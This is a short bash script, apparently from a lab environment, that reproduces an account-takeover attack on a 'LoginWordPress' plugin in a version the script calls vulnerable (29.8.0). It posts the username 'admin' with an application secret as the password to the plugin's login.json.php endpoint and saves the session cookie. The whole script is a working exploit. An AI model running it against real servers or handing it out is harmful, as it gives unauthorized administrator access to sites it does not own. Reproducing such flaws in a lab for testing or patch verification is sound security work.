#!/usr/bin/env bash
# Send the LoginWordPress takeover request. Default target is the vulnerable 29.8.0.
# Usage: ./attack.sh [http://HOST:18082]
set -euo pipefail
cd "$(dirname "$0")"
source .env.lab

TARGET=${1:-http://$HOST_IP:18081}
APP=${APP:-OSC2W7VSb0QsAkprIgGyajOS}

curl -s -c /tmp/av_attack.jar -X POST \
  -H "Origin: $TARGET" \
  -H "Referer: $TARGET/" \
  --data-urlencode 'WPuser=admin' \
  --data-urlencode "WPpass=$APP" \
  "$TARGET/plugin/LoginWordPress/view/login.json.php"
echo
